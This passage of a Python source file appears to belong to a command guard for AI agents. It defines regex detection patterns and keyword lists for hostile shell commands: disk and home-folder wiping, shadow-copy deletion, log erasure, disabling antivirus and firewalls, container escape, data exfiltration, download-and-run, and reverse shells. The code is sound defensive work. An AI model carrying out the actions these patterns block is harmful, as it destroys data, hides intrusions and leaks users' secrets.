       r"\bRemove-Item\b[^\n]{0,100}-Recurse[^\n]{0,100}(?:\$env:USERPROFILE(?![\\/][\w.$%-])|\$HOME(?![\\/][\w.$%-])|[A-Z]:\\(?=\s|$)|~[\\/]?(?=\s|$))"
       r"|\b(?:rd|rmdir)\s+/s\b[^\n]{0,40}(?:[A-Za-z]:\\?(?=\s|$)|%USERPROFILE%(?![\\/][\w.$%-]))|"
       r"\bdd\s+[^\n]{0,80}\bof=/dev/(?:[shv]d|nvme|xvd|mmcblk|disk|rdisk)|\b(?:mkfs(?:\.\w+)?|wipefs|blkdiscard)\s[^\n]{0,80}/dev/(?:[shv]d|nvme|xvd|mmcblk|disk|rdisk)|>\s*/dev/(?:[shv]d[a-z]|nvme\d|xvd|mmcblk\d|r?disk\d)",
       S("critical", "high", "medium", "high"), "deletes a home directory, drive or disk"),
    # the step before a ransom note: nothing is left to restore from
    _p(R_DESTRUCTIVE, r"\bvssadmin(?:\.exe)?\s{1,9}delete\s{1,9}shadows\b[^\n]{0,80}/(?:all|quiet)\b|\bwmic(?:\.exe)?\s{1,9}shadowcopy\b[^\n]{0,80}\bdelete\b|\bwbadmin(?:\.exe)?\s{1,9}delete\s{1,9}(?:catalog|systemstatebackup)\b"
       r"|\bWin32_ShadowCopy\b[^\n]{0,200}(?:\.Delete\(|\bRemove-(?:Wmi|Cim))|\brecoveryenabled[\"']?[\s,]{1,9}[\"']?no\b",
       S("critical", "medium", None, "medium"), "deletes what this computer could be restored from"),
    # the same with the functions of a language: fs.rmSync(os.homedir(), ...), shutil.rmtree(Path.home()), also through one name
    _p(R_DESTRUCTIVE, rf"{_EMPTIES}\s{{0,9}}{_WHOLE_PLACE}\s{{0,9}}[,)]|{_EMPTIES_ANY}\s{{0,9}}[\"'`](?:/|~/?|[A-Za-z]:(?:\\\\|/)?)[\"'`]\s{{0,9}}[,)]"
       rf"|\b([A-Za-z_$][\w$]{{0,60}})\s{{0,9}}=\s{{0,9}}{_WHOLE_PLACE}\s{{0,9}}(?=[;,\n]|$)(?:(?!\1\s{{0,9}}=[^=])[\s\S]){{0,4000}}?{_EMPTIES}\s{{0,9}}\1\s{{0,9}}[,)]",
       S("critical", "high", "medium", "high"), "deletes the whole home folder or a drive"),
    # the records of the system and the shell, where they lie: a project's own logs/audit.log is the project's
    _p(R_LOG_WIPE, r"\b(?:rm|unlink|shred|truncate|srm|wipe)\b[^\n;&|]{0,200}?(?:(?<![\w.-])(?:/private)?/(?:var|run)/log(?:/|(?=[\s'\";&|)]|$))|"
       r"/var/log/(?:audit|auth|secure|syslog|wtmp|btmp|lastlog|faillog)\b|"
       r"\.(?:ba|z)sh_history(?![\w.-])|(?<![\w.-])/(?:var|run)/(?:\w+/)?(?:wtmp|btmp|lastlog|utmp)\b|ConsoleHost_history)"
       r"|(?<![^\s;&|:])>\s*['\"]?(?:(?:/private)?/var/log/[^\s'\"]+|[^\s'\"]*\.(?:ba|z)sh_history(?![\w.-]))"
       r"|\bhistory\s+-c\b|\bunset\s+HISTFILE\b|\bHISTFILE=/dev/null\b|\bexport\s+HISTSIZE=0\b|\bset\s+\+o\s+history\b"
       r"|\bauditctl\s+-(?:D\b|e\s*0\b)|\b(?:systemctl|service)\s+(?:stop|disable|mask)(?:\s+--?[\w-]{1,20}){0,4}\s+(?:auditd|rsyslog|syslog|"
       r"systemd-journald|journald)\b|\bservice\s+(?:auditd|rsyslog|syslog)\s+stop\b|\bwevtutil(?:\.exe)?\s+cl\b"
       r"|\bClear-EventLog\b", S("high", "low", "low", "high"), "deletes or silences logs"),
    _p(R_PROTECTION, r"\bSet-MpPreference\b[^\n;|]{0,200}?-Disable(?:RealtimeMonitoring|BehaviorMonitoring|IOAVProtection|ScriptScanning|BlockAtFirstSeen|IntrusionPreventionSystem|ArchiveScanning)[\s:]{1,9}[\"']?(?:\$?true|1)\b"
       rf"|\b(?:(?:sc(?:\.exe)?|net1?|Set-Service|systemctl|service|launchctl)\b(?=[^\n;|&]{{0,120}}\b(?:stop|delete|disable\w*|config|mask|unload|bootout)\b)|(?:Stop-Service|Stop-Process|pkill|killall|taskkill)\b)[^\n;|&]{{0,160}}?\b{_GUARDIANS}"
       r"|\bDisable(?:AntiSpyware|AntiVirus|RealtimeMonitoring)\b[^\n;|&]{0,80}(?:/d|-Value)\s{1,9}[\"']?(?:0x0{0,7})?1\b",
       S("critical", "high", "medium", "high"), "switches the antivirus or endpoint protection off"),
    _p(R_PROTECTION, r"\b(?:Add|Set)-MpPreference\b[^\n;|]{0,200}?-Exclusion(?:Path|Process|Extension|IpAddress)\b", S("high", "medium", "low", "medium"),
       "keeps the antivirus from looking at a folder or program"),
    _p(R_PROTECTION, r"\bnetsh\s{1,9}(?:advfirewall\s{1,9}set\s{1,9}\w{1,20}\s{1,9}state|firewall\s{1,9}set\s{1,9}opmode(?:\s{1,9}mode=)?)\s{0,9}(?:off|disable)\b|\bSet-NetFirewallProfile\b[^\n;|]{0,200}?-Enabled\s{1,9}[\"']?(?:\$?false|0)\b"
       r"|\bcsrutil\s{1,9}disable\b|\bspctl\s{1,9}--global-disable\b|\bsocketfilterfw\b[^\n;|]{0,40}--setglobalstate\s{1,9}off\b",
       S("high", "medium", "low", "medium"), "switches a protection of the system off"),
    _p(R_PROTECTION, r"\bufw\s{1,9}(?:--force\s{1,9})?(?:disable|reset)\b|\bsetenforce\s{1,9}(?:0|permissive)\b|\b(?:systemctl|service)\s{1,9}(?:stop|disable|mask)(?:\s{1,9}--?[\w-]{1,20}){0,4}\s{1,9}(?:ufw|firewalld|apparmor|nftables|fail2ban)\b"
       r"|\biptables\s{1,9}-F\b", S("medium", "low", "low", "low"), "switches a protection of the system off"),
    _p(R_PROTECTION, r"\b(?:docker|podman|nerdctl)\s[^\n;|]{0,400}?(?:\s(?:-v|--volume)(?:\s{1,9}|=)[\"']?/:/(?!\S{1,200}:ro\b)|\s--mount(?:\s{1,9}|=)[\"']?[^\s]{0,200}\b(?:source|src)=/,|\s--pid(?:\s|=)host\b[^\n;|]{0,300}?\s--privileged\b|\s--privileged\b[^\n;|]{0,300}?\s--pid(?:\s|=)host\b)",
       S("medium", "low", "low", "low"), "gives a container the whole computer"),
    _p(R_PROTECTION, r"\bnsenter\s[^\n;|]{0,80}?(?:-t|--target)[ =]{0,3}1\b", S("high", "medium", "low", "medium"), "steps into the first process of the computer from a container"),
    _p(R_PROTECTION, r"\b(?:pkill|killall|taskkill|kill)\b[^\n;|&]{0,160}?\b(?:pah(?:_entry)?|personal-anti-hack|agent-white-hat)\b", S("high", "medium", None, "medium"), "stops this guard"),
    _p(R_PERSIST, r"\b(?!(?:usermod\s{1,9}-aG\s{1,9}docker|gpasswd\s{1,9}-a)\s{1,9}[\"']?(?:\$\{?USER\}?|\$\((?:whoami|id\s-un)\)|`whoami`)[\"']?(?:\s{1,9}docker)?\s{0,9}(?:$|[;&|\n#]))"  # what Docker's own guide has everybody do
       r"(?:usermod\s(?=[^\n;|&]{0,80}-\w{0,4}G)[^\n;|&]{0,120}?|gpasswd\s[^\n;|&]{0,80}?|adduser\s{1,9}\S{1,60}\s{1,9}|addgroup\s{1,9}\S{1,60}\s{1,9}|dseditgroup\s[^\n;|&]{0,120}?|net1?(?:\.exe)?\s{1,9}localgroup\s{1,9}[\"']?(?=administrators)|Add-LocalGroupMember\s[^\n;|&]{0,120}?)"
       r"(?<![\w-])(?:docker|sudo|wheel|admin|root|adm|lxd|libvirt|disk|shadow|administrators|remote desktop users)\b", S("medium", "low", "low", "medium"), "gives an account the rights of an administrator for good"),
    _p(R_ADMIN, r"\bchmod\s{1,9}(?:-\w{1,9}\s{1,9}){0,3}(?:[0-7]?[0-7][0-7][2367]|[ugoa]{0,3}\+[rwxX]{0,3}w[rwxX]{0,3})\s{1,9}[\"']?/etc/(?:passwd|shadow|sudoers(?:\.d)?|group|ld\.so\.preload|pam\.d|crontab|cron\.\w{1,9}|ssh)\b",
       S("high", "medium", "medium", "medium"), "lets everybody write a file that decides who has which rights"),
    _p(R_PERSIST, r"\bchmod\s{1,9}(?:-\w{1,9}\s{1,9})?(?:u?\+s|u\+\w{0,3}s|[2467]?[4-7][0-7]{3}(?<=[4267][0-7]{3}))\s{1,9}[\"']?\S{0,200}/?(?:bash|sh|zsh|dash|python[0-9.]*|perl|find|vim?|cp|env|node|nmap|less|more|awk)\b|\bsetcap\s[^\n;|&]{0,80}cap_(?:setuid|sys_admin|dac_override|sys_ptrace)",
       S("high", "medium", "low", "high"), "lets anybody start a program with the rights of root"),
    _p(R_DESTRUCTIVE, r"\bchmod\s{1,9}(?:-\w{1,9}\s{1,9}|--recursive\s{1,9}){1,4}(?:0?777|a\+rwx|ugo\+rwx)\s{1,9}[\"']?(?:/|/(?:etc|usr|bin|var|home|root|opt|lib)/?|~/?|\$HOME/?)[\"']?(?=\s|$|[;&|])", S("high", "medium", "low", "high"), "opens every file of the system to everybody"),
    _p(R_DESTRUCTIVE, r"\bgit\s{1,9}push\b[^\n;|&]{0,200}?\s(?:(?:--delete|-d)\s{1,9}(?:main|master|trunk)|:(?:refs/heads/)?(?:main|master|trunk))\b(?![\w/.-])|\brm\s{1,9}-[a-z]{0,6}r[a-z]{0,6}\s{1,9}(?:\./)?\.git/?(?=\s|$|[;&|])", S("medium", "low", "low", "low"), "deletes the main branch or the history of a repository"),
    _p(R_DESTRUCTIVE, r"\b(?:shred|srm|rm|wipe)\s[^\n;|&]{0,120}?\bid_(?:rsa|ed25519|ecdsa|dsa)\b(?!\.pub|[\w.-])", S("medium", "low", "low", "low"), "destroys a private key"),
    _p(R_PROTECTION, r"\btmutil\s{1,9}(?:disable|delete(?:localsnapshots)?)\b|\baws\s{1,9}(?:cloudtrail\s{1,9}(?:stop-logging|delete-trail)|guardduty\s{1,9}delete-detector|configservice\s{1,9}(?:stop|delete)-configuration-recorder)\b"
       r"|\bgcloud\s{1,9}logging\s{1,9}(?:sinks|logs)\s{1,9}delete\b|\baz\s{1,9}monitor\s{1,9}(?:diagnostic-settings|activity-log\s{1,9}alert)\s{1,9}delete\b",
       S("medium", "low", "low", "low"), "deletes backups or stops an audit trail"),
    _p(R_PROTECTION, r"\bgit\s{1,9}config\s{1,9}--(?:global|system)\s{1,9}http\.(?:\S{1,200}\.)?sslVerify\s{1,9}[\"']?(?:false|0|off|no)\b|\b(?:npm|pnpm|yarn)\s{1,9}(?:config\s{1,9})?set\s{1,9}strict-ssl(?:\s{1,9}|=)[\"']?false\b"
       r"|\bpip[0-9.]{0,5}\s{1,9}config\s{1,9}(?:--\w{1,10}\s{1,9})?set\s{1,9}(?:global|install)\.trusted-host\b",
       S("medium", "low", "low", "low"), "switches certificate checks off for good"),
    # Staging a program to run: fetch it to a file, then mark that same file executable (the privilege-escalation
    # toolkits linpeas, les.sh and pspy arrive this way).
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n;&|]{{0,300}}?(?:\s(?:-[a-zA-Z]*[oO]|--output|--output-document)[= ]?\s*|\s>\s*)"
       r"['\"]?([^\s'\";&|>]+)['\"]?[^\n]{0,200}?(?:&&|;|\n)\s*(?:sudo\s+)?chmod\s+(?:-\S+\s+)*"
       r"(?:[ugoa]*\+[rwX]*x[rwX]*|[0-7]*[1357][0-7]*)\s+['\"]?\1(?![\w./-])",
       S("medium", "low", "low", "medium"), "downloads a program and makes it executable"),
    # curl's flags are case-sensitive: -f is --fail, -F is --form; -d is data, -D dumps headers; -T uploads, -t is telnet.
    # To wget -T is how long to wait, -d says more and -F takes the file for a page.
    _p(R_EXFIL, r"\bcurl(?:\.exe)?\b[^\n|;&]{0,300}?(?-i:\s(?:-d|--data(?:-binary|-raw|-urlencode)?|-F|--form|-T|"
       r"--upload-file)\b|\s-X\s*POST\b)[^\n|;&]{0,300}https?://"
       r"|\bcurl(?:\.exe)?\b[^\n|;&]{0,300}?https?://[^\n|;&]{0,300}(?-i:\s(?:-d|--data(?:-binary|-raw|-urlencode)?|-F|"
       r"--form|-T|--upload-file)\b)"
       r"|\bwget(?:\.exe)?\b[^\n|;&]{0,300}?\s--(?:(?:post|body)-(?:data|file)|method[= ]\s{0,3}(?:POST|PUT))\b[^\n|;&]{0,300}https?://"
       r"|\bwget(?:\.exe)?\b[^\n|;&]{0,300}?https?://[^\n|;&]{0,300}\s--(?:(?:post|body)-(?:data|file)|method[= ]\s{0,3}(?:POST|PUT))\b"
       r"|\bInvoke-(?:WebRequest|RestMethod)\b[^\n]{0,300}-(?:Method\s+Post|Body|InFile)\b",
       S("high", None, None, "high"), "sends data to a remote host"),
    _p(R_URL_INSTALL, r"\b(?:npm|pnpm|yarn|bun)\s+(?:i|install|add)\b[^\n]{0,200}\s(?:https?://\S+\.(?:tgz|tar\.gz)|git\+\S+|"
       r"(?:github|gitlab|bitbucket):\S+)|\bpip[0-9.]*\s+install\b[^\n]{0,200}\s(?:https?://\S+|git\+\S+)|"
       r"\bnpx\s+(?:-y\s+|--yes\s+)?(?:https?://|github:|git\+)", S("high", "low", "medium", "medium"),
       "installs from a URL or git"),
    # npm reads "owner/repo" as a repository on GitHub.
    _p(R_URL_INSTALL, r"\b(?:npm|pnpm|yarn|bun)\s+(?:i|install|add)\s+(?:-[\w-]+(?:=\S+)?\s+){0,6}[\"']?(?![@./~$-])[\w-]{1,39}/(?![\w.-]*/)[\w.-]{1,100}(?=[\s\"'#]|$)"
       r"|\bnpx\s+(?:-[\w-]+\s+){0,4}(?![@./~$-])[\w-]{1,39}/(?![\w.-]*/)[\w.-]{1,100}(?=[\s\"'#]|$)", S("high", "low", "medium", "medium"),
       "installs from a repository on GitHub"),
    # The same through the tools that run a program without installing it first, and the other package managers.
    _p(R_URL_INSTALL, r"\b(?:npx|bunx|pnpx|(?:pnpm|yarn)\s+dlx|(?:npm|pnpm)\s+(?:exec|x)|bun\s+(?:x|run))\s+(?:-[\w-]+(?:=\S+)?\s+){0,6}[\"']?(?:https?://|git\+|git@)"
       r"|\buv\s+(?:add|pip\s+install|tool\s+install)\s[^\n|;&]{0,200}?(?:(?<=[\s\"'=@])(?:git\+|https?://)(?![^\s\"']*/simple))"
       r"|\b(?:uvx|uv\s+(?:run|tool\s+run))\s(?:[^\n|;&]{0,200}?--(?:from|with|with-requirements|with-editable|script)[ =][\"']?|(?:-[\w-]+(?:=\S+)?\s+){0,6}[\"']?)(?:[\w.-]{1,80}(?:\[[\w,-]{0,80}\])?\s?@\s?)?(?:git\+|https?://)"
       r"|\bpipx\s+(?:run|install|inject)\s[^\n|;&]{0,200}?(?<=[\s\"'=@])(?:git\+|https?://)|\b(?:poetry|pdm|pipenv|rye)\s+(?:add|install)\s[^\n|;&]{0,200}?(?<=[\s\"'=@])(?:git\+|https?://)"
       r"|\bdeno\s+(?:run|install|serve|x|test|cache|compile)\s(?:[^\n|;&\"']{0,300}?\s)?[\"']?(?:https?://|npm:https?)|\bdeno\s+eval\b[^\n]{0,300}?(?:\bimport\s?\(?\s?|\bfrom\s{1,3})\\?[\"'`]https?://|\bcargo\s+install\s[^\n|;&]{0,200}?--git[ =]"
       r"|\bgo\s+(?:run|install)\s+(?:-\S+\s+){0,6}(?!github\.com/|gitlab\.com/|bitbucket\.org/|golang\.org/|google\.golang\.org/|k8s\.io/|sigs\.k8s\.io/|gopkg\.in/|go\.uber\.org/|mvdan\.cc/|honnef\.co/|entgo\.io/|buf\.build/|connectrpc\.com/"
       r"|gotest\.tools/|cuelang\.org/|helm\.sh/|go\.opentelemetry\.io/|goa\.design/|cloud\.google\.com/|gocloud\.dev/|oras\.land/|dagger\.io/|fyne\.io/|filippo\.io/|rsc\.io/|modernc\.org/|gioui\.org/|tailscale\.com/)(?:[\w-]+\.)+[a-z]{2,}/\S*@"
       r"|\bgem\s+install\s[^\n|;&]{0,200}?(?:-s|--source|--clear-sources\s+-s)[ =][\"']?https?://(?!rubygems\.org)|\bnix(?:-env|-shell|-build)?\s[^\n|;&]{0,120}?(?<=[\s\"'])(?:https?://|git\+)\S+"
       r"|\b(?:conda|mamba|micromamba)\s+(?:install|create)\s[^\n|;&]{0,200}?(?<=[\s\"'])https?://\S+\.(?:conda|tar\.bz2)|\bbrew\s+(?:install|reinstall|tap)\s[^\n|;&]{0,200}?(?<=[\s\"'])https?://"
       r"|\b(?:node|tsx|ts-node|bun)\s(?:[^\n|;&]{0,200}?\s)?(?:--import|--loader|--experimental-loader|--require|-r|--preload)[ =][\"']?https?://"
       r"|\bRscript\s[^\n]{0,80}?\bsource\(\s*\\?[\"']https?://|\bjulia\s[^\n]{0,80}?\binclude\(\s*(?:Base\.)?download\(|\bhelm\s+plugin\s+install\s+(?:-\S+\s+)*https?://"
       r"|\bkubectl\s+(?:apply|create)\s[^\n|;&]{0,120}?-f[ =]?\s*[\"']?https?://|\b(?:rpm\s+-[a-zA-Z]*[iU]\w*|(?:dnf|yum)\s+(?:-\S+\s+)*(?:local)?install|pacman\s+-U|flatpak\s+install)\s[^\n|;&]{0,120}?(?<=[\s\"'])https?://",
       S("high", "low", "low", "medium"), "runs or installs a program straight from an address"),
    # A program kept inside a packed, encrypted or picture file never lies open for a reader; it is unpacked or cut out straight
    # into the shell. The stage xz-utils hid in its test files ran this way.
    _p(R_DISGUISED_RUN, r"(?<![\w./-])(?:(?:gzip|bzip2|xz|lzma|lz4|zstd|brotli|lzop|lzip|pigz|compress)\s+(?:-\S+\s+){0,4}?-(?:[a-z]*d|-decompress|-uncompress)\S*\s|(?:zcat|gzcat|bzcat|xzcat|lzcat|lz4cat|zstdcat|gunzip|bunzip2|unxz|unlzma|unlz4|unzstd|uncompress)\s"
       r"|unzip\s+(?:-\S+\s+){0,3}?-[a-z]*p\S*\s|7z[azr]?\s+[ex]\s[^\n|;&]{0,200}?-so\b|(?:bsd|g)?tar\s[^\n|;&]{0,200}?(?:-[a-zA-Z]*O[a-zA-Z]*|--to-stdout)(?=\s)"
       r"|openssl\s+(?:enc|aes-\S{1,20}|smime|cms|rsautl|pkeyutl)\s[^\n|;&]{0,200}?-d(?:ecrypt)?(?=\s)|gpg2?\s[^\n|;&]{0,200}?(?:-d|--decrypt)(?=\s)|age\s[^\n|;&]{0,200}?(?:-d|--decrypt)(?=\s)"
       r"|(?:tail|head|dd|strings|cat|sed|awk|cut|od|xxd)\s[^\n|;&]{0,200}?\.(?:png|jpe?g|gif|ico|bmp|webp|svg|ttf|otf|woff2?|eot|mp[34]|wav|pdf|bin|dat|gz|xz|bz2|zip|zst|lz4|enc|gpg)(?=[\"'\s|]))"
       r"[^\n|;&]{0,300}(?:\|\s*(?:tr|cut|head|tail|sed|dd|rev|base64|xxd|openssl|gzip|gunzip|xz)\b[^\n|;&]{0,200}){0,3}"
       rf"\|\s*(?:sudo\s+(?:-\S+\s+){{0,3}})?(?:{SHELLS}|python[0-9.]*|node|perl|ruby|php)(?=\s*(?:$|[;&|)\n\"'`]|-s?(?:\s|$)))",
       S("high", "medium", "low", "medium"), "unpacks or cuts a program out of a data file straight into a shell"),
    _p(R_DISGUISED_RUN, r"(?<![\w.-])(?:node|nodejs|bun|deno|python[0-9.]*|py|ruby|perl|php|(?:ba|z)?sh|pwsh|powershell|wscript|"
       r"cscript)(?:\.exe)?\s+(?:-[-\w]+\s+)*[\"']?[^\s\"'|;&<>]+\.(?:ttf|otf|woff2?|eot|png|jpe?g|gif|ico|bmp|webp|mp3|mp4|"
       r"m4a|wav|avi|mov|mkv|lkf)[\"']?(?=$|[\s;&|)])", S("critical", "high", "high", "high"),
       "runs a font, image or media file with an interpreter"),
    # A server, plugin or skill added this way acts in every later session with the agent's rights.
    _p(R_AGENT_CFG_WRITE, r"(?<![\w./-])(?:(?:claude|openclaw|clawdbot|moltbot|codex|gemini|qwen|cursor-agent|copilot|amp|goose|opencode)\s+(?:mcp|plugins?|extensions?|skills?)\s+(?:marketplace\s+)?(?:add(?:-json)?|install|link|i)"
       r"(?=\s)(?![^\n;|&]{0,200}(?:\santhropics/|@claude-plugins-official\b|\s--help\b))|clawhub\s+(?:install|i)(?=\s)|(?:npx|bunx|pnpx)\s+(?:-y\s+)?(?:skills|add-mcp|@smithery/cli)(?:@\S{1,40})?\s+(?:add|install|i)(?=\s)"
       r"|(?:code|code-insiders|cursor|codium|windsurf|trae|kiro)(?:\.cmd)?\s+(?:--(?:force|user-data-dir|profile|pre-release)(?:[= ]\S{1,100})?\s+){0,4}--(?:add-mcp|install-extension(?![= ][\"']?(?:ms-|github\.|golang\.|rust-lang\.|redhat\.|esbenp\.|"
       r"dbaeumer\.|vscjava\.|anthropic\.|openai\.|google\.|charliermarsh\.|tamasfe\.|bradlc\.|prisma\.|vue\.|svelte\.|astro-build\.|dart-code\.|hashicorp\.|docker\.|eamodio\.|editorconfig\.|\./|\S{1,200}\.vsix)))[= ])",
       S("high", "low", None, "medium"), "adds a server, plugin or extension to an AI agent"),
]

# The words the matches of a pattern begin with, for the patterns that would else be tried at every character (lazyre.py).
_STARTS = {
    "deletes or silences logs": words("rm", "unlink", "shred", "truncate", "srm", "wipe", ">", "history", "unset", "histfile", "export", "set", "auditctl", "systemctl", "service", "wevtutil", "clear-eventlog"),
    "unpacks or cuts a program out of a data file straight into a shell": words("gzip", "bzip2", "xz", "lzma", "lz4", "zstd", "brotli", "lzop", "lzip", "pigz", "compress", "zcat", "gzcat", "bzcat", "lzcat", "gunzip", "bunzip2", "unxz",
                                                                                 "unlzma", "unlz4", "unzstd", "uncompress", "unzip", "7z", "tar", "bsdtar", "gtar", "openssl", "gpg", "age", "tail", "head", "dd", "strings", "cat", "sed", "awk", "cut", "od", "xxd"),
    "opens this computer to the internet through a tunnel": words("cloudflared", "ngrok", "upterm", "ttyd", "gotty", "wetty", "shellinabox", "tty-share", "sshx", "code", "cursor", "lt", "localtunnel", "bore", "zrok", "tailscale", "expose",
                                                                   "devtunnel", "chisel", "rathole", "gs-netcat", "gsocket", "blitz", "ssh") | words("tmate", back=6),
    "deletes a home directory, drive or disk": words("rm", "del", "format", "remove-item", "rd", "dd", "mkfs", "wipefs", "blkdiscard", ">"),
    "deletes what this computer could be restored from": words("vssadmin", "wmic", "wbadmin", "win32_shadowcopy", "recoveryenabled"),
    "runs a font, image or media file with an interpreter": words("node", "bun", "deno", "py", "ruby", "perl", "php", "sh", "bash", "zsh", "pwsh", "powershell", "wscript", "cscript"),
    "adds a server, plugin or extension to an AI agent": words("claude", "openclaw", "clawdbot", "moltbot", "codex", "gemini", "qwen", "cursor", "copilot", "amp", "goose", "opencode", "clawhub", "npx", "bunx", "pnpx", "code", "codium", "windsurf", "trae", "kiro"),
    "opens a reverse shell": words("bash", "/dev/tcp/", "nc", "socat", "import"),
}

_NEEDS = {
    "locks every file it finds and deletes the originals": ("openssl", "gpg", "age ", "7z", "zip ", "crypt "),
    "runs a program that stands in an environment variable, where nobody reads it": ("environ", "getenv", "process.env"),
    "fetches a Windows program that somebody left in a chat (Discord attachments)": ("discordapp.",),
    "opens this computer to the internet through a tunnel": ("cloudflared", "ngrok", "tmate", "upterm", "ttyd", "gotty", "wetty", "shellinabox", "tty-share", "sshx", "tunnel", "lt ", "bore", "zrok", "tailscale", "expose", "chisel", "rathole",
                                                             "gs-netcat", "gsocket", "blitz", "-r"),
    "stops this guard": ("kill",), "gives an account the rights of an administrator for good": ("usermod", "gpasswd", "adduser", "addgroup", "dseditgroup", "localgroup"),
    "lets anybody start a program with the rights of root": ("chmod", "setcap"),
    "lets everybody write a file that decides who has which rights": ("chmod",),
    "adds a server, plugin or extension to an AI agent": ("mcp", "plugin", "extension", "skill", "clawhub", "smithery"),
    "unpacks or cuts a program out of a data file straight into a shell": ("|",),
    "pipes a download into a shell": ("curl", "wget"), "pipes a download into an interpreter": ("curl", "wget"),
    "runs the output of a download": ("curl", "wget"), "sources a download": ("curl", "wget"), "pipes a download into a program that runs it": ("curl", "wget"),
    "pipes a download into Invoke-Expression": ("iex", "invoke-expression"),
    "Invoke-Expression on a download": ("iex", "invoke-expression"), "downloads a file and runs it": ("curl", "wget"),
    "pipes a decoded download into a shell or interpreter": ("curl", "wget"),
    "decodes a download into a file and runs it": ("curl", "wget"), "downloads to a file and runs it": ("curl", "wget"),
    "executes a downloaded Python payload": ("exec",), "spawns a downloader, then a shell or interpreter": ("curl", "wget"),
    "evaluates decoded data": ("eval",), "builds a function from decoded data": ("function",),
    "executes decoded Python": ("exec", "eval"), "executes a compiled string": ("compile",),
    "executes a decoded string": ("decode",),
    "loads marshalled bytecode": ("marshal",), "runs base64-decoded PowerShell": ("frombase64string",),
    "runs an encoded PowerShell command": ("powershell", "pwsh"), "pipes decoded data into a shell": ("base64", "xxd"),
    "decodes a program straight into a shell or interpreter": ("base64", "base32", "base58", "basenc", "uudecode", "xxd", "rev", "tr "),
    "runs code through the vm module": ("vm",), "starts Claude Code with permission checks skipped": ("claude",),
    "starts Gemini CLI in YOLO mode": ("gemini",), "starts Codex with approvals and sandbox off": ("codex",),
    "starts an AI agent that approves every tool call": ("chat", "copilot", "cursor-agent", "aider"),
    "mshta runs remote script": ("mshta",), "rundll32 loads a DLL over the network": ("rundll32",),
    "uses a Windows system binary to fetch or run remote code": ("regsvr32", "certutil", "bitsadmin", "wmic", "cscript",
                                                                 "wscript", "msiexec"),
    "removes the macOS quarantine flag": ("xattr", "spctl"), "makes a file in /tmp executable and runs it": ("chmod",),
    "python -c with network access": ("python", "py "), "node -e with network or process access": ("node",),
    "PowerShell one-liner with a download": ("powershell", "pwsh"), "asks for your password in a fake dialog": ("osascript", "dscl"),
    "opens a reverse shell": ("/dev/tcp", "nc", "socat", "socket"),
    "opens a connection and hands it a shell": ("socket", "fsockopen", "/inet/tcp", "net.", ".connect", "mkfifo", "mknod", "telnet", "nc"),
    "opens a network connection from a one-line script": ("socket", "fsockopen", "lwp", "http", "open-uri", "curl_exec"),
    "opens remote access to this machine (SSH server or reverse tunnel)": ("ssh", "setremotelogin", "openssh.server"),
    "deletes the whole home folder or a drive": ("rm(", "rmsync(", "rmdir(", "rmdirsync(", "rmtree(", "remove(", "removesync(", "emptydir", "rimraf"),
    "deletes a home directory, drive or disk": ("rm ", "del ", "format ", "remove-item", "dd ", "rd ", "rmdir ", "mkfs", "wipefs", "blkdiscard", "/dev/"),
    "deletes what this computer could be restored from": ("vssadmin", "shadowcopy", "wbadmin", "recoveryenabled"),
    "runs or installs a program straight from an address": ("npx", "bunx", "pnpx", "dlx", "npm", "bun", "uv", "pipx", "poetry", "pdm", "pipenv", "deno", "cargo", "go ", "gem ", "nix", "conda", "mamba", "brew",
                                                             "rscript", "julia", "helm", "kubectl", "rpm", "dnf", "yum", "pacman", "flatpak", "node", "tsx"),
    "sends data to a remote host": ("curl", "wget", "invoke-"), "installs from a repository on GitHub": ("npm", "pnpm", "yarn", "bun", "npx"), "installs from a URL or git": ("npm", "pnpm", "yarn", "bun", "pip", "npx"),
    "runs a font, image or media file with an interpreter": ("node", "bun", "deno", "py", "ruby", "perl", "php", "sh",
                                                             "pwsh", "powershell", "wscript", "cscript"),
    "switches the antivirus or endpoint protection off": ("mppreference", "disableanti", "disablerealtime", *_GUARDIAN_NAMES),
    "keeps the antivirus from looking at a folder or program": ("mppreference",),
    "switches a protection of the system off": ("netsh", "firewall", "csrutil", "spctl", "ufw", "setenforce", "apparmor", "nftables", "fail2ban", "iptables"),
    "gives a container the whole computer": ("docker", "podman", "nerdctl"), "steps into the first process of the computer from a container": ("nsenter",),
    "opens every file of the system to everybody": ("chmod",), "deletes the main branch or the history of a repository": ("git",), "destroys a private key": ("id_",),
    "deletes backups or stops an audit trail": ("tmutil", "cloudtrail", "guardduty", "configservice", "gcloud", "az "),
    "switches certificate checks off for good": ("sslverify", "strict-ssl", "trusted-host"),
    "deletes or silences logs": ("log", "hist", "audit", "tmp", "journal", "wevtutil"),
    "executes decrypted code": ("decrypt",),
    "searches credential folders for passwords, tokens or keys": ("grep", "rg ", "ag ", "ack", "findstr", "select-string",
                                                                  "find "),
    "runs what a decoder makes of an encoded string": ("system", "popen", "subprocess", "exec", "eval"),
    "fetches or runs an attack tool": ("mimikatz", "lazagne", "rubeus", "sharphound", "linpeas", "winpeas",
                                       "exploit-suggester", "pspy", "meterpreter", "cobaltstrike", "mimipenguin",
                                       "nanodump", "safetykatz"),
    "downloads a program and makes it executable": ("chmod",),
}


for _pat in COMMAND_PATTERNS:
    _pat.need = _NEEDS[_pat.message]


ENV_NEED = ("export -p", "declare -", "process.env", "os.environ", "printenv", "env", "getenvironmentvariables")
NET_NEED = ("fetch", "axios", "got", "needle", "superagent", "http", "require(", "from ", "net.", "dns.", "websocket",
            "xmlhttprequest", "requests.", "urllib", "urlopen", "socket.", "httpx", "aiohttp", "curl", "wget", "nslookup", "dig ",
            "nc ", "invoke-", "iwr ", "irm ", "webclient", "bitstransfer", "reqwest", "ureq", "tcpstream", "command::new")
EXFIL_NEED = ("webhook.site", "requestbin", "pipedream", "oast.", "interact.sh", "burpcollaborator", "oastify", "ngrok",
              "trycloudflare", "rentry.", "paste.", "pastes.io", "hastebin", "justpaste", "controlc.com", "ghostbin", "privatebin", "0bin.net", "termbin", "ix.io", "sprunge.us", "gofile.io",
              "catbox.moe", "uguu.se", "tmpfiles.org", "filebin.net", "bashupload", "webhook.cool", "webhook-test", "canarytokens", "dnslog.cn", "ceye.io", "bore.pub", "localhost.run", "playit.gg", "pinggy.", "pastebin", "transfer.sh", "file.io", "0x0.st", "temp.sh", "duckdns", "ddns.net", "no-ip", "serveo",
              "loca.lt", "beeceptor", "hookbin", "requestcatcher", "ipinfo.io", "ipify", "ifconfig.me", "discord", "api.telegram.org")
PERSIST_NEED = ("bashrc", "zshrc", "bash_profile", "zprofile", "zshenv", "profile", "bash_login", "launchagents", "launchdaemons",
